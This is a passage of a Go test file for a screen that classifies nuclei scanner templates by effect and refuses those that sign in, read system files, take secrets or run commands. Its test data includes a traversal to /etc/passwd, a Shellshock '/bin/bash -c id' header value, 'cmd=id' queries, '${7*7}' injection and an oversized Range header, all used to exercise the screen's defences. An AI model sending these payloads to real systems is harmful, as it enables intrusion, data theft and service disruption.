			if got := refusals(t, "detect", text); len(got) == 0 || !strings.HasPrefix(got[0], "detect/bad.yaml: ") {
				t.Errorf("%s: got %q", other, got)
			}
		}
	}
}

// Each effect is held by the set whose profile is approved for it and by no other, and none changes something or runs a command.
func TestEachEffectIsHeldByItsOwnSetAlone(t *testing.T) {
	const signs = "id: x\ninfo:\n  name: x\n  severity: high\n  tags: default-login\nhttp:\n  - raw:\n      - |\n        POST /login HTTP/1.1\n        Host: {{Hostname}}\n\n" +
		"        user={{u}}&password={{p}}\n    attack: pitchfork\n    payloads:\n      u: [admin]\n      p: [admin]\n"
	const reads = "id: x\ninfo:\n  name: x\n  severity: high\n  tags: lfi\nhttp:\n  - method: GET\n    path:\n      - '{{BaseURL}}/x?f=../../etc/passwd'\n" +
		"    matchers:\n      - type: regex\n        regex: ['root:.*:0:0:']\n"
	const runs = "id: x\ninfo:\n  name: x\n  severity: high\n  tags: rce\nhttp:\n  - method: GET\n    path:\n      - '{{BaseURL}}/x'\n"
	sign, read := "it signs in: it sends a user name and a password; ", "it reads a file: its request names a system file and its matcher looks for that file's words; "
	for _, c := range []struct{ name, text, set, want string }{
		{"a look", httpTemplate, "detect", ""}, {"a look", httpTemplate, "default-logins", ""}, {"a look", httpTemplate, "file-read", ""}, {"a look", httpTemplate, "kev-verify", ""},
		{"a sign-in", signs, "default-logins", ""}, {"a sign-in", signs, "detect", sign + "the detect set holds templates that look alone"},
		{"a sign-in", signs, "file-read", sign + "the file-read set holds templates that look or read a file alone"},
		{"a file", reads, "file-read", ""}, {"a file", reads, "detect", read + "the detect set holds templates that look alone"},
		{"a file", reads, "default-logins", read + "the default-logins set holds templates that look or sign in alone"},
		{"a file", reads, "kev-verify", ""}, {"a sign-in", signs, "kev-verify", sign + "the kev-verify set holds templates that look or read a file alone"},
	} {
		got := problems(root(t, map[string]string{c.set + "/bad.yaml": c.text}))
		if (c.want == "" && len(got) != 0) || (c.want != "" && !slices.Equal(got, []string{c.set + "/bad.yaml: " + c.want})) {
			t.Errorf("%s in %s: want %q, got %q", c.name, c.set, c.want, got)
		}
	}
	for _, set := range webSets {
		if got := problems(root(t, map[string]string{set + "/bad.yaml": runs})); len(got) != 1 || !strings.Contains(got[0], "it runs a command on the target") {
			t.Errorf("a command in %s: got %q", set, got)
		}
	}
}

// No set may hold a template that changes something, takes a secret, runs a command or does what the screen cannot tell.
func TestNoSetHoldsAnEffectWithNoApproval(t *testing.T) {
	for _, set := range sets {
		held := setEffects[set]
		if !slices.Contains(held, looks) || slices.Contains(held, changes) || slices.Contains(held, runsCommand) || slices.Contains(held, takesSecret) || slices.Contains(held, cannotTell) {
			t.Errorf("%s holds %q", set, held)
		}
	}
	if len(setEffects) != len(sets) {
		t.Errorf("%d sets have effects, not %d", len(setEffects), len(sets))
	}
}

// Two hundred and more templates of the release name the newest version of a WordPress plugin in a payload that no request sends and a
// matcher compares: a plain look. One that sends a value of a list is still none.
func TestAListNoRequestSendsIsForTheMatchersAlone(t *testing.T) {
	const plugin = "id: x\ninfo:\n  name: x\n  severity: info\nhttp:\n  - method: GET\n    path:\n      - '{{BaseURL}}/wp-content/plugins/x/readme.txt'\n" +
		"    payloads:\n      last_version: helpers/wordpress/plugins/x.txt\n    matchers:\n      - type: dsl\n        dsl:\n          - compare_versions(seen, concat(\"< \", last_version))\n"
	files := map[string]string{"detect/bad.yaml": plugin, "detect/helpers/wordpress/plugins/x.txt": "2.8.4"}
	if got := problems(root(t, files)); len(got) != 0 {
		t.Errorf("a version for the matcher: %q", got)
	}
	// In the address each line of the list is sent, so each is judged as if it were written there.
	files["detect/bad.yaml"] = strings.Replace(plugin, "/readme.txt", "/{{last_version}}", 1)
	if got := problems(root(t, files)); len(got) != 0 {
		t.Errorf("a version in the address: %q", got)
	}
	files["detect/helpers/wordpress/plugins/x.txt"] = "2.8.4\ndelete-all"
	want := "detect/bad.yaml: the screen cannot tell what it does to the target, so it is refused: a request that tries values from a list"
	if got := problems(root(t, files)); !slices.Contains(got, want) {
		t.Errorf("a word that acts in the list: want %q, got %q", want, got)
	}
	files["detect/helpers/wordpress/plugins/x.txt"] = "2.8.4"
	// concat puts no other word together unseen.
	files["detect/bad.yaml"] = strings.Replace(plugin, "concat(\"< \", last_version)", "concat(\"ui\", \"d=\")", 1)
	want = "detect/bad.yaml: the screen cannot tell what it does to the target, so it is refused: its matcher puts its words together from pieces, with \"concat\""
	if got := problems(root(t, files)); !slices.Contains(got, want) {
		t.Errorf("a word in pieces: want %q, got %q", want, got)
	}
	for _, name := range []string{"BaseURL", "Hostname"} {
		files["detect/bad.yaml"] = strings.Replace(plugin, "last_version:", name+":", 1)
		if got := problems(root(t, files)); len(got) == 0 {
			t.Errorf("a list named %s passes", name)
		}
	}
}

// A plugin's readme is a file of plain text whatever the plugin is called, so asking for wp-reset's resets nothing. The words of
// any other address of the same plugin count as they do elsewhere.
func TestAPluginsReadmeIsAPlainLookWhateverThePluginIsCalled(t *testing.T) {
	ask := func(address string) []string {
		return problems(root(t, map[string]string{"detect/bad.yaml": strings.Replace(httpTemplate, "/login", address, 1)}))
	}
	for _, name := range []string{"add-to-any", "copy-delete-posts", "password-protected", "wp-reset"} {
		if got := ask("/wp-content/plugins/" + name + "/readme.txt"); len(got) != 0 {
			t.Errorf("%s: %q", name, got)
		}
	}
	for _, address := range []string{"/wp-content/plugins/wp-reset/readme.txt?reset=1", "/wp-content/plugins/wp-reset/reset.php", "/wp-content/plugins/x/reset/readme.txt",
		"/wp-content/plugins/wp-reset/readme.txt/", "/x/wp-content/plugins/wp-reset/readme.txt", "/wp-content/plugins/reset%2Fall/readme.txt"} {
		if got := ask(address); len(got) == 0 {
			t.Errorf("%s passes", address)
		}
	}
}

// A plain read that brings home a secret or data of people ran unsigned: a camera's administrator by its author's own words, a
// zipped configuration by the file its matcher waits for, a list of users by its address.
func TestALookThatBringsHomeASecretOrDataOfPeopleIsRefused(t *testing.T) {
	const page = "  - method: GET\n    path: ['{{BaseURL}}%s']\n    matchers:\n      - type: word\n        words: ['%s']\n"
	const info = "id: x\ninfo:\n  name: x\n  severity: info\n%shttp:\n" + page
	for _, row := range []struct{ said, path, word, want string }{
		{"  description: Shows the administrator credentials of a camera.\n", "/current_config/account", "sonia", `its author speaks of "credentials"`},
		{"  impact: An attacker reads e-mail addresses.\n", "/wp-json/x/v1/list", "ok", `its author speaks of "e mail addresses"`},
		{"  description: It may expose sensitive information.\n", "/info", "ok", `its author speaks of "sensitive"`},
		{"", "/v1/cs/configs", "attachment;filename=", `its matcher waits for a file, by "attachment"`},
		{"", "/apisix/admin/migrate/export", "ok", `its request's address asks for "export"`},
		{"", "/api/v1/users", "ok", `its request's address asks for "users"`},
		{"", "/uploads/app-debug.log", "ok", `its request's address asks for ".log"`},
		{"", "/user/login", "ok", ""}, {"", "/users/sign_in", "ok", ""}, {"", "/downloader/", "ok", ""},
		{"", "/api/backup", "ok", `its request's address asks for "backup"`}, {"", "/backup/", "ok", ""},
		{"  description: The sign-in page of a password safe.\n", "/", "ok", ""},
		{"  description: Keeps passwords.\n", "/wp-content/plugins/export-users/readme.txt", "ok", ""},
		// What a server prints of itself, and of the last visitor: PHP's settings page, a debugger's page, the containers it runs.
		{"", "/?q=info", "PHP Extension", `its matcher waits for "php extension"`}, {"", "/?pp=env", "ok", `its request's address asks for "pp=env"`},
		{"", "/tool/view/phpinfo.view.php", "ok", `its request's address asks for "phpinfo"`}, {"", "/_debugbar/open", "ok", `its request's address asks for "_debugbar"`},
		{"", "/__clockwork/latest", "ok", `its request's address asks for "__clockwork/latest"`}, {"", "/__clockwork/app", "ok", ""},
		{"", "/frontend/web/debug/default/view", "ok", `its request's address asks for "debug/default"`},
		{"", "/_users/_all_docs", "ok", `its request's address asks for "_all_docs"`},
		{"", "/api/v1/namespaces/default/pods", "ok", `its request's address asks for "pods"`}, {"", "/podcasts", "ok", ""},
		// A settings file that is known by the name of a key it holds; the same word on a sign-in page is a field's.
		{"", "/provider.tf", "access_key", `its matcher waits for "access_key" in a settings file`},
		{"", "/config/configuration.yml", "password", `its matcher waits for "password" in a settings file`},
		{"", "/admin/login", "password", ""}, {"", "/config/app.yml", "ok", ""},
	} {
		got := refusals(t, "detect", fmt.Sprintf(info, row.said, row.path, row.word))
		if row.want == "" && len(got) != 0 || row.want != "" && (len(got) != 1 || !strings.Contains(got[0], "takes a secret") || !strings.Contains(got[0], row.want)) {
			t.Errorf("%s %s: want %q, got %q", row.said, row.path, row.want, got)
		}
	}
	for id, passes := range map[string]bool{"windmill-panel": true, "unauthenticated-mongo-express": false, "openvpn-monitor": false,
		"graphql-get-method": true, "jboss-jmx-console-unauth": true, "readme-md": true, "wp-add-search-to-menu-fpd": true, "wp-registration-enabled": true, "wp-svg-support-fpd": true,
		"CVE-2024-33939": false, "CVE-2026-49060": false, "CVE-2026-5032": false, "alibaba-canal-info-leak": false, "cockroachdb-information-disclosure": false,
		"cockroachdb-unauth-exposure": false, "gitlab-api-user-enum": false, "lvmeng-uts-disclosure": false, "tekon-info-leak": false,
		// Read by a second person: lists of people and of their jobs, a question to a database, and a page that runs a spelling program.
		"clickhouse-unauth-api": false, "kubeflow-dashboard-unauth": false, "manage-engine-ad-search": false, "nostr-json-exposure": false, "unauth-temporal-web-ui": false, "webeditors-check-detect": false} {
		text := strings.Replace(fmt.Sprintf(info, "", "/api/version", "ok"), "id: x", "id: "+id, 1)
		if passes {
			text = strings.Replace(text, "severity: info", "severity: info\n  description: Runs scripts with your secrets.", 1)
		}
		if got := refusals(t, "detect", text); (len(got) == 0) != passes {
			t.Errorf("%s: %q", id, got)
		}
	}
}

// A router's page gave its Wi-Fi passphrase to a template that ran unsigned, and a database's schema file its address, password and all.
func TestAnExtractorOrAMatcherThatWantsAPassphraseOrADatabasesAddressTakesASecret(t *testing.T) {
	const text = "id: x\ninfo:\n  name: x\n  severity: info\nhttp:\n  - method: GET\n    path: ['{{BaseURL}}/page']\n"
	const passes = "    matchers:\n      - type: word\n        words: ['ok']\n"
	for rest, want := range map[string]string{
		"    matchers:\n      - type: regex\n        regex: ['var passphraseKey12=\"(.*)\";']\n":       "its matcher looks for the value of",
		passes + "    extractors:\n      - type: regex\n        regex: ['passphraseKey12=\"(.*)\"']\n": "takes a secret",
		passes + "    extractors:\n      - type: regex\n        regex: ['(?i)mysql:\\/\\/[^\"]+']\n":   "its extractor takes",
		"    matchers:\n      - type: word\n        words: ['Passphrase:']\n":                          "",
	} {
		got := refusals(t, "detect", text+rest)
		if want == "" && len(got) != 0 || want != "" && (len(got) == 0 || !strings.Contains(strings.Join(got, "\n"), want)) {
			t.Errorf("%s: want %q, got %q", rest, want, got)
		}
	}
}

// A sign-in as guest needs no password, and it opens a session on the target all the same.
func TestATemplateThatOpensASessionAsGuestIsNoLook(t *testing.T) {
	const text = "id: %s\ninfo:\n  name: x\n  severity: info\nhttp:\n  - method: GET\n    path: ['{{BaseURL}}/page']\n    matchers:\n      - type: word\n        words: ['ok']\n"
	if got := refusals(t, "detect", fmt.Sprintf(text, "teamcity-guest-login-enabled")); len(got) == 0 || !strings.Contains(got[0], "opens a session as guest") {
		t.Errorf("got %q", got)
	}
	if got := refusals(t, "detect", fmt.Sprintf(text, "teamcity-detect")); len(got) != 0 {
		t.Errorf("got %q", got)
	}
}

// A visit is a plain GET of the front page, of a plugin's readme or of an address a person has read. What it does is known, so nothing its
// author, its address or its matcher says speaks against it. One thing more in the request and it is no visit.
func TestAVisitIsALookWhateverIsSaidOfIt(t *testing.T) {
	const about = "  tags: rce,dos,sqli,fileupload\n  classification:\n    cwe-id: CWE-94\n"
	const waits = "    matchers:\n      - type: dsl\n        dsl: ['duration>=6', 'contains(body, \"ui\" + \"d=\")']\n"
	get := func(address string) string {
		return "  - method: GET\n    path:\n      - '{{BaseURL}}" + address + "'\n"
	}
	raw := func(line, rest string) string {
		return "  - raw:\n      - |\n        " + line + " HTTP/1.1\n        Host: {{Hostname}}\n" + rest
	}
	title := func(text string) string {
		return strings.Replace(one(about, text), "name: x", "name: X <= 1.2 - Remote Code Execution", 1)
	}
	for _, text := range []string{get("") + waits, get("/") + waits, get("/wp-content/plugins/reset/readme.txt"), raw("GET /", "        Accept: */*\n        User-Agent: Mozilla/5.0 (X11; Linux)\n"),
		get("/") + "    headers:\n      Accept-Language: en\n", strings.Replace(get(""), "GET", "HEAD", 1), strings.Replace(get(""), "GET", "OPTIONS", 1),
		get("") + "    redirects: true\n    max-redirects: 2\n"} {
		if got := refusals(t, "detect", title(text)); len(got) != 0 {
			t.Errorf("%q: got %q", text, got)
		}
	}
	for _, text := range []string{get("/?a=b"), get("/#a"), get("/x"), get("/index.php"), strings.Replace(get(""), "GET", "POST", 1), strings.Replace(get(""), "GET", "TRACE", 1),
		raw("GET /", "        Cookie: a=b\n"), raw("GET /", "        Range: bytes=0-18446744073709551615\n"), raw("GET /", "        Range: bytes=0-10\n"),
		raw("GET /", "        Content-Type: ${7*7}\n"), raw("GET /", "\n        a=b\n"), raw("GET /", "    unsafe: true\n"),
		get("/{{p}}") + "    payloads:\n      p: [a]\n"} {
		if got := refusals(t, "detect", title(text)); len(got) == 0 {
			t.Errorf("%q passes", text)
		}
	}
	// In a set that runs on a signature its author's word stands, since what was signed is the template as it was read.
	for _, set := range []string{"default-logins", "file-read"} {
		if got := refusals(t, set, title(get("/"))); len(got) == 0 {
			t.Errorf("%s holds it", set)
		}
	}
	// A page of its own keeps what is said of a secret: only the front page and the open pages hold none.
	if got := refusals(t, "detect", one("  tags: token\n", get("/setup/start"))); len(got) != 1 || !strings.Contains(got[0], "it takes a secret") {
		t.Errorf("got %q", got)
	}
}

// Each address of the list is a visit by itself, and the same address with anything behind or before it is not.
func TestAnAddressAPersonHasReadIsThatAddressAlone(t *testing.T) {
	if len(visited) < 100 {
		t.Fatalf("%d addresses", len(visited))
	}
	for address := range visited {
		get := asked{method: "GET", address: address}
		said := authored{finding: finding{runsCommand, "x"}}
		if got := effectOf(get, nil, "", said); got.effect != looks {
			t.Errorf("%s: %q", address, got)
		}
		for _, other := range []string{address + "x", address + "&a=b", "/a" + address} {
			if !visited[other] && effectOf(asked{method: "GET", address: other}, nil, "", said).effect == looks {
				t.Errorf("%s is a visit", other)
			}
		}
		if got := effectOf(asked{method: "POST", address: address}, nil, "", authored{}); got.effect != changes && got.effect != runsCommand {
			t.Errorf("a POST to %s: %q", address, got)
		}
	}
}

// A list in an address is judged one value at a time, each as if it were written there, so one value that is no look refuses the whole.
func TestAListInAnAddressIsJudgedValueByValue(t *testing.T) {
	const get = "  - method: GET\n    path:\n      - '{{BaseURL}}"
	list := func(values string) string { return "    payloads:\n      p: [" + values + "]\n" }
	two := strings.TrimSuffix(strings.Repeat("a, ", 200), ", ")
	for _, text := range []string{get + "/{{p}}'\n" + list("admin, manager/html, a.php"), get + "/{{p}}/login'\n" + list("a, b"), get + "{{p}}'\n" + list("/a, /b/c, /"),
		get + "/{{p}}'\n" + list(two), "  - method: GET\n    path:\n      - '{{RootURL}}{{p}}'\n" + list("/a")} {
		if got := refusals(t, "detect", one("", text)); len(got) != 0 {
			t.Errorf("%q: got %q", text[:60], got)
		}
	}
	for _, c := range []struct{ text, want string }{
		{get + "/{{p}}'\n" + list("admin, a/delete"), "tries values from a list"}, {get + "/{{p}}'\n" + list("admin, 'a?cmd=id'"), "tries values from a list"},
		{get + "/{{p}}'\n" + list("a, third.example/x"), "tries values from a list"}, {get + "/{{p}}'\n" + list(two+", a"), "tries values from a list"},
		{get + "/{{p}}/{{q}}'\n" + list("a") + "      q: [b]\n", "tries values from a list"}, {get + "/x?api_key={{p}}'\n" + list("dev, test"), "sends a key of its own"},
		{get + "/{{p}}'\n" + list("a, .env"), "tries values from a list"},
		{get + "{{p}}'\n" + list("/a, '@third.example'"), "does not start at"}, {get + "{{p}}'\n" + list("/a, .third.example"), "does not start at"},
		{get + "{{p}}'\n" + list("/a, 1"), "does not start at"}, {get + "{{q}}'\n" + list("/a"), "does not start at"}, {get + "{{p}}'\n    payloads:\n      p: []\n", "does not start at"},
		{get + "{{p}}'\n    payloads:\n      p: helpers/wordlists/x.txt\n", "does not start at"},
	} {
		if got := refusals(t, "detect", one("", c.text)); len(got) == 0 || !slices.ContainsFunc(got, func(line string) bool { return strings.Contains(line, c.want) }) {
			t.Errorf("%q: want %q, got %q", c.text[:60], c.want, got)
		}
	}
}

// How a plain address may be written: a part behind a number sign, a page of the site to go back to, and an empty query. None of them
// may name another host, a path of the server or an action.
func TestAnAddressMayNameAPageOfItsOwnSite(t *testing.T) {
	get := func(address string) string {
		return one("", "  - method: GET\n    path:\n      - '{{BaseURL}}"+address+"'\n")
	}
	for _, address := range []string{"/#/login", "/ui/#!/a/b", "/index.html#en", "/login?next=/admin/", "/login?return=", "/#/login?redirect=%2F", "/a/LogOn?ReturnUrl=%2fa%2fb.aspx", "/login.do?",
		"/x?s=/admin/Index/index"} {
		if got := refusals(t, "detect", get(address)); len(got) != 0 {
			t.Errorf("%s: got %q", address, got)
		}
	}
	for _, address := range []string{"/#/proxy/third.example/x", "/#/x?u=192.0.2.7", "/a/third.example#x", "/login?next=//third.example", "/login?next=/a/third.example/", "/login?next=http:x", "/login?next=/etc/x",
		"/login?next=/a/../b", "/login?url=/a", "/login?file=/a", "/x?s=/etc/hosts", "/x?s=/a/third.example", "/x?s=a/b", "/#/delete/all", "/#/x?cmd=id", "/x?u=//a", "/x?dns=q80BAAAB", "/a/sse", "/api/events/", "/a/stream", "/x?token=a", "/x?user_password=a", "/x?pwd=a", "/accounts/register?a=b", "/account/delete/register"} {
		if got := refusals(t, "detect", get(address)); len(got) == 0 {
			t.Errorf("%s passes", address)
		}
	}
}

// A template's own headers are judged as a raw request's are, and a range asks for a page's first bytes alone: one that ends past every
// number a server holds has stopped a server.
func TestHeadersBesideAPathAreJudgedAsARawRequestsAre(t *testing.T) {
	ask := func(headers string) []string {
		return refusals(t, "detect", one("", "  - method: GET\n    path:\n      - '{{BaseURL}}/a'\n    headers:\n"+headers))
	}
	for _, headers := range []string{"      Accept: text/html\n      Referer: '{{BaseURL}}/b'\n", "      Range: bytes=0-3000\n", "      Pragma: akamai-x-cache-on\n", "      Fastly-Debug: 1\n"} {
		if got := ask(headers); len(got) != 0 {
			t.Errorf("%q: got %q", headers, got)
		}
	}
	for _, c := range [][2]string{{"      Cookie: a=b\n", "sends the header"}, {"      X-Forwarded-For: 127.0.0.1\n", "sends the header"}, {"      X-HTTP-Method: PUT\n", "another method"},
		{"      User-Agent: ${7*7}\n", "runs a command"}, {"      Range: bytes=0-18446744073709551615\n", "first ones"}, {"      Range: bytes=18-20\n", "first ones"}, {"      Host: third.example\n", "or is Host"},
		{"      hOST: '{{Hostname}}'\n", "or is Host"}, {"      'A b': c\n", "not plain"}, {"      '{{BaseURL}}': c\n", "not plain"}, {"      Accept: \"a\\r\\nHost: b\"\n", "line break"},
		{"      Accept: '{{randstr}}'\n", "a request that renders"}, {"      - Accept\n", "not names and values"}} {
		if got := ask(c[0]); len(got) == 0 || !slices.ContainsFunc(got, func(line string) bool { return strings.Contains(line, c[1]) }) {
			t.Errorf("%q: want %q, got %q", c[0], c[1], got)
		}
	}
	// The same on a raw request, whose headers nuclei sends beside those of the block.
	got := refusals(t, "detect", one("", "  - raw:\n      - |\n        GET /a HTTP/1.1\n        Host: {{Hostname}}\n    headers:\n      Cookie: a=b\n"))
	if len(got) != 1 || !strings.Contains(got[0], "sends the header \"Cookie\"") {
		t.Errorf("a raw request: %q", got)
	}
}

// The word for a file read says nothing of a page's own files that a project ships: what it is built from. Any other file counts as before.
func TestAProjectsOwnFilesAreALook(t *testing.T) {
	ask := func(address string) []string {
		return refusals(t, "detect", one("  tags: lfi,files\n", "  - method: GET\n    path:\n      - '{{BaseURL}}"+address+"'\n"))
	}
	for _, address := range []string{"/package.json", "/a/package-lock.json", "/yarn.lock", "/requirements.txt", "/.npmignore", "/Rakefile"} {
		if got := ask(address); len(got) != 0 {
			t.Errorf("%s: got %q", address, got)
		}
	}
	for _, address := range []string{"/php.ini", "/appsettings.json", "/Dockerfile", "/phpunit.xml", "/package.json.old", "/xpackage.json", "/package.json?a=b", "/../package.json", "/.mailmap", "/haproxy.cfg"} {
		if got := ask(address); len(got) == 0 {
			t.Errorf("%s passes", address)
		}
	}
	// A picture told by the hash of its own bytes is a look; a hash the page prints is not.
	const get = "  - method: GET\n    path:\n      - '{{BaseURL}}/a.gif'\n    matchers:\n      - type: dsl\n        dsl: ["
	if got := refusals(t, "detect", one("", get+"'\"44c856843ce2631b1d6968ac11fa9ec4\" == md5(body)']\n")); len(got) != 0 {
		t.Errorf("a picture: %q", got)
	}
	for _, look := range []string{`md5(body) == "44c856843ce2631b1d6968ac11fa9ec4"`, `"44c856843ce2631b1d6968ac11fa9ec4" == md5(body_1)`, `contains(body, "http_request_duration_seconds")`} {
		if got := refusals(t, "detect", one("", get+"'"+look+"']\n")); len(got) != 0 {
			t.Errorf("%s: %q", look, got)
		}
	}
	for _, delay := range []string{"duration>=6", "6<=duration", "duration_2 >= 6"} {
		if got := refusals(t, "detect", one("", get+"'"+delay+"']\n")); len(got) == 0 {
			t.Errorf("%s passes", delay)
		}
	}
	if got := refusals(t, "detect", one("", get+"'contains(body, \"44c856843ce2631b1d6968ac11fa9ec4\")']\n")); len(got) == 0 {
		t.Error("a hash the page prints passes")
	}
}

// A flow, headers beside an address and a list behind the target's name were read for looks. A sign-in or a file read runs on a signature,
// and none was made for one written so.
func TestTheFormsReadForLooksAreForLooksAlone(t *testing.T) {
	const passwd = "    matchers:\n      - type: regex\n        regex: ['root:.*:0:0:']\n"
	read := "  - method: GET\n    path:\n      - '{{BaseURL}}/x?f=../../etc/passwd'\n" + passwd
	for _, c := range []struct{ text, want string }{
		{strings.Replace(one("", read), "http:\n", "flow: http(1)\nhttp:\n", 1), "a flow"}, {one("", read+"    headers:\n      Accept: a\n"), "headers beside its address"},
		{one("", strings.Replace(read, "/x?f", "{{p}}?f", 1)+"    payloads:\n      p: [/a]\n"), "a list right behind the target's name"},
		{one("", strings.Replace(read, "/x?f", "/{{path}}?f", 1)+"    payloads:\n      path: [a]\n"), "a list named path"},
	} {
		if got := refusals(t, "file-read", c.text); len(got) != 1 || !strings.HasSuffix(got[0], "a request that is no plain look has "+c.want) {
			t.Errorf("want %q, got %q", c.want, got)
		}
	}
	if got := refusals(t, "file-read", one("", read)); len(got) != 0 {
		t.Errorf("the read as it was: %q", got)
	}
}

// A visit sets the author's word and the matcher aside, so it may send nothing a list of the template brings: such a value in a header made
// a server run a command, and no word spoke against it.
func TestAVisitSendsNoValueOfAListInAHeader(t *testing.T) {
	for _, header := range []string{"User-Agent", "Content-Type", "Referer"} {
		for _, value := range []string{"() { :; }; /bin/bash -c id", "plain"} {
			text := one("  tags: rce\n", "  - raw:\n      - |\n        GET / HTTP/1.1\n        Host: {{Hostname}}\n        "+header+": {{p}}\n    payloads:\n      p: [\""+value+"\"]\n    matchers:\n      - type: word\n        words: ['uid=']\n")
			if got := refusals(t, "detect", text); len(got) == 0 {
				t.Errorf("%s: %s passes", header, value)
			}
		}
	}
}
